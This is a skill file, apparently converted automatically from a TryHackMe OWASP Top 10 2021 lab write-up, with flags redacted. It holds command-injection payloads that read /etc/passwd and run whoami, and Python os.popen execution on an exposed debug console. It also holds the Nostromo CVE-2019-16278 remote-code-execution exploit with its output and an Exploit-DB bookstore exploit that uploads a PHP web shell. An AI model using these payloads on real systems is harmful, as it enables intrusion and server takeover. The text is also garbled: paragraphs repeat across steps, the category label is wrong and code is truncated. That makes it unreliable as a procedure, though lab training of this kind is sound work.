---
id: challenge-owasp-top-10-2021-67fb19
name: OWASP Top 10 2021
description: Learn about and exploit each of the OWASP Top 10 vulnerabilities; the 10 most critical web security risks.
category: crypto
triggers: [owasp top 10 2021, hash_cracking, owasp top 10 2021.md, owasp, top]
tools: [netcat, python, file, john, openssl, docker, dig]
artifacts: [.db, .txt, .gz]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-648e78913be8
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# OWASP Top 10 2021

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-648e78913be8.json` (`TECH-04F66556B43C738D`)
**Source validation:** `imported`

## When to use

- OWASP Top 10 2021
- hash_cracking
- OWASP Top 10 2021.md

## Steps

### 1. Broken Access Control (IDOR Challenge)

Insecure Direct Object Reference IDOR or Insecure Direct Object Reference refers to an access control vulnerability where you can access resources you wouldn't ordinarily be able to see. This occurs when the programmer exposes a Direct Object Reference, which is just an identifier that refers to specific objects within the server. By object, we could mean a file, a user, a bank account in a banking application, or anything really. For example, let's say we're logging into our bank account, and a Documented artifact: GET /note.php?note_id=0 HTTP/1.1 <REDACTED_FLAG>

### 2. Cryptographic Failures (Supporting Material 1)

The most common way to store a large amount of data in a format easily accessible from many locations is in a database. This is perfect for something like a web application, as many users may interact with the website at any time. Database engines usually follow the Structured Query Language (SQL) syntax. In a production environment, it is common to see databases set up on dedicated servers running a database service such as MySQL or MariaDB; however, databases can also be stored as files. These Documented artifact: user@linux$ ls -l -rw-r--r-- 1 user user 8192 Feb 2 20:33 example.db user@linux$ file example.db example.db: SQLite 3.x database, last written using SQLite version 3039002, file counter 1, database pages 2, cookie 0x1, schema 4, UTF-8, version-valid-for 1

### 3. Cryptographic Failures (Supporting Material 1) (command 2)

The most common way to store a large amount of data in a format easily accessible from many locations is in a database. This is perfect for something like a web application, as many users may interact with the website at any time. Database engines usually follow the Structured Query Language (SQL) syntax. In a production environment, it is common to see databases set up on dedicated servers running a database service such as MySQL or MariaDB; however, databases can also be stored as files. These Documented artifact: user@linux$ sqlite3 example.db SQLite version 3.39.2 2022-07-21 15:24:47 Enter ".help" for usage hints. sqlite>

### 4. Cryptographic Failures (Supporting Material 1) (command 3)

The most common way to store a large amount of data in a format easily accessible from many locations is in a database. This is perfect for something like a web application, as many users may interact with the website at any time. Database engines usually follow the Structured Query Language (SQL) syntax. In a production environment, it is common to see databases set up on dedicated servers running a database service such as MySQL or MariaDB; however, databases can also be stored as files. These Documented artifact: user@linux$ sqlite3 example.db SQLite version 3.39.2 2022-07-21 15:24:47 Enter ".help" for usage hints. sqlite> .tables customers

### 5. Cryptographic Failures (Challenge)

It's now time to put what you've learnt into practice! For this challenge, connect to the web application at http://{target_ip}:81/. Answer the questions below Have a look around the web app. The developer has left themselves a note indicating that there is sensitive data in a specific directory. What is the name of the mentioned directory? Have a look at the source code on the /login page. /assets* Navigate to the directory you found in question one. What file stands out as being likely to co Documented artifact: view-source:http://{target_ip}:81/login.php Index of /assets Parent Directory css/ fonts/ images/ js/ webapp.db ┌──(witty㉿kali)-[~/Downloads] └─$ file webapp.db webapp.db: SQLite 3.x database, last written using SQLite version 3022000, file counter 255, database pages 7, 1st free page 5, free pages 1, cookie 0x6, schema 4, UTF-8, version-valid-for 255 ┌──(witty㉿kali)-[~/Downloads] └─$ sqlite3 webapp.db SQLite version 3.40.1 2022-12-28 14:03:47 Enter ".help" for usage hints. s

### 6. 3.1. Command Injection

Command Injection Command Injection occurs when server-side code (like PHP) in a web application makes a call to a function that interacts with the server's console directly. An injection web vulnerability allows an attacker to take advantage of that call to execute operating system commands arbitrarily on the server. The possibilities for the attacker from here are endless: they could list files, read their contents, run some basic commands to do some recon on the server or whatever they wanted

### 7. 3.1. Command Injection (command 2)

Command Injection Command Injection occurs when server-side code (like PHP) in a web application makes a call to a function that interacts with the server's console directly. An injection web vulnerability allows an attacker to take advantage of that call to execute operating system commands arbitrarily on the server. The possibilities for the attacker from here are endless: they could list files, read their contents, run some basic commands to do some recon on the server or whatever they wanted Documented artifact: $(ls) ------------------------------- \ ^__^ \ (oo)\_______ (__)\ )\/\ ||----w | || || $(getent passwd | awk -F: '$3>=1000 && $1!="nobody" {print $1}') _ - \ ,__, \ (oo)____ (__) )\ ||--|| * $(whoami) ________ -------- \ \ .--. |o_o | |:_/ | // \ \ (| | ) /'\_ _/`\ \___)=(___/ $(grep "^apache:" /etc/passwd | cut -d: -f7) _______________ --------------- \ / \ //\ \ |\___/| / \// \\ /0 0 \__ / // | \ \ / / \/_/ // | \ \ @_^_@'/ \/_ // | \ \ //_^_/ \/_ // | \ \ ( //) | \/// | 

### 8. 4. Insecure Design

Insecure Design Insecure design refers to vulnerabilities which are inherent to the application's architecture. They are not vulnerabilities regarding bad implementations or configurations, but the idea behind the whole application (or a part of it) is flawed from the start. Most of the time, these vulnerabilities occur when an improper threat modelling is made during the planning phases of the application and propagate all the way up to your final app. Some other times, insecure design vulnerab Documented artifact: What's your favourite color? green Password Reset Success: The password for user joseph has been reset to 0LCfXYB9bpaWPE notes.txt Remember to move private files out of the server! flag.txt <REDACTED_FLAG> cat img

### 9. 5. Security Misconfiguration

Security Misconfiguration Security Misconfigurations are distinct from the other Top 10 vulnerabilities because they occur when security could have been appropriately configured but was not. Even if you download the latest up-to-date software, poor configurations could make your installation vulnerable. Security misconfigurations include: Poorly configured permissions on cloud services, like S3 buckets. Having unnecessary features enabled, like services, pages, accounts or privileges. Default ac

```python
import os; print(os.popen("ls -l").read())
```

**Expected:** [console ready] >>> print('hi') hi >>> import os; print(os.popen("ls -l").read()) total 24 -rw-r--r-- 1 root root 249 Sep 15 05:07 Dockerfile -rw-r--r-- 1 root root 1411 Feb 3 04:28 app.py -rw-r--r-- 1 root root 137 Sep 15 05:05 requirements.txt drwxr-xr-x 2 root root 4096 Sep 15 05:06 templates -rw-r--r-- 1 root root 8192 Mar 9 18:47 todo.db >>> import os; print(os.popen("cat app.py").read()) import os from flask import Flask, render_template, request, redirect, url_for from flask_sqlalchemy im

### 10. Vulnerable and Outdated Components - Exploit

Recall that since this is about known vulnerabilities, most of the work has already been done for us. Our main job is to find out the information of the software and research it until we can find an exploit. Let's go through that with an example web application. _Nostromo 1.9.6_ What do you know? This server has the default page for the Nostromo web server. Now that we have a version number and a software name, we can use Exploit-DB to try and find an exploit for this particular version. Lucky u Documented artifact: user@linux$ python 47837.py Traceback (most recent call last): File "47837.py", line 10, in cve2019_16278.py NameError: name 'cve2019_16278' is not defined

**Expected:** user@linux$ python2 47837.py 127.0.0.1 80 id _____-2019-16278 _____ _______ ______ _____\ \ _____\ \_\ | | | / / | | / /| || / / /|/ / /___/| / / /____/||\ \ \ |/| |__ |___|/ | | |____|/ \ \ \ | | | \ | | _____ \| \| | | __/ __ |\ \|\ \ |\ /| |\ \ / \ | \_____\| | | \_______/ | | \____\/ | | | /____/| \ | | / | | |____/| \|_____| || \|_____|/ \|____| | | |____|/ |___|/ HTTP/1.1 200 OK Date: Fri, 03 Feb 2023 04:58:34 GMT Server: nostromo 1.9.6 Connection: close uid=1001(_nostromo) gid=1001(_nostr

### 11. Vulnerable and Outdated Components - Exploit (command 2)

Recall that since this is about known vulnerabilities, most of the work has already been done for us. Our main job is to find out the information of the software and research it until we can find an exploit. Let's go through that with an example web application. _Nostromo 1.9.6_ What do you know? This server has the default page for the Nostromo web server. Now that we have a version number and a software name, we can use Exploit-DB to try and find an exploit for this particular version. Lucky u

```python
# Exploit Title: nostromo 1.9.6 - Remote Code Execution
# Date: 2019-12-31
# Exploit Author: Kr0ff
# Vendor Homepage:
# Software Link: http://www.nazgul.ch/dev/nostromo-1.9.6.tar.gz
# Version: 1.9.6
# Tested on: Debian
# CVE : CVE-2019-16278

cve2019_16278.py  # This line needs to be commented.

#!/usr/bin/env python
```

**Expected:** user@linux$ python2 47837.py 127.0.0.1 80 id _____-2019-16278 _____ _______ ______ _____\ \ _____\ \_\ | | | / / | | / /| || / / /|/ / /___/| / / /____/||\ \ \ |/| |__ |___|/ | | |____|/ \ \ \ | | | \ | | _____ \| \| | | __/ __ |\ \|\ \ |\ /| |\ \ / \ | \_____\| | | \_______/ | | \____\/ | | | /____/| \ | | / | | |____/| \|_____| || \|_____|/ \|____| | | |____|/ |___|/ HTTP/1.1 200 OK Date: Fri, 03 Feb 2023 04:58:34 GMT Server: nostromo 1.9.6 Connection: close uid=1001(_nostromo) gid=1001(_nostr

### 12. Vulnerable and Outdated Components - Lab

Navigate to http://{target_ip}:84 where you'll find a vulnerable application. All the information you need to exploit it can be found online. Answer the questions below What is the content of the /opt/flag.txt file? <REDACTED_FLAG>*

**Expected:** You know it's a bookstore application. You should check for recent unauthenticated bookstore apps RCEs. https://www.exploit-db.com/exploits/47887 ┌──(witty㉿kali)-[~/Downloads] └─$ python3 47887.py http://{target_ip}:84 > Attempting to upload PHP web shell... > Verifying shell upload... > Web shell uploaded to http://{target_ip}:84/bootstrap/img/XHkm9Gmx4J.php > Example command usage: http://{target_ip}:84/bootstrap/img/XHkm9Gmx4J.php?cmd=whoami > Do you wish to launch a shell here? (y/n): y RCE 

## Placeholders to review

`CVE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
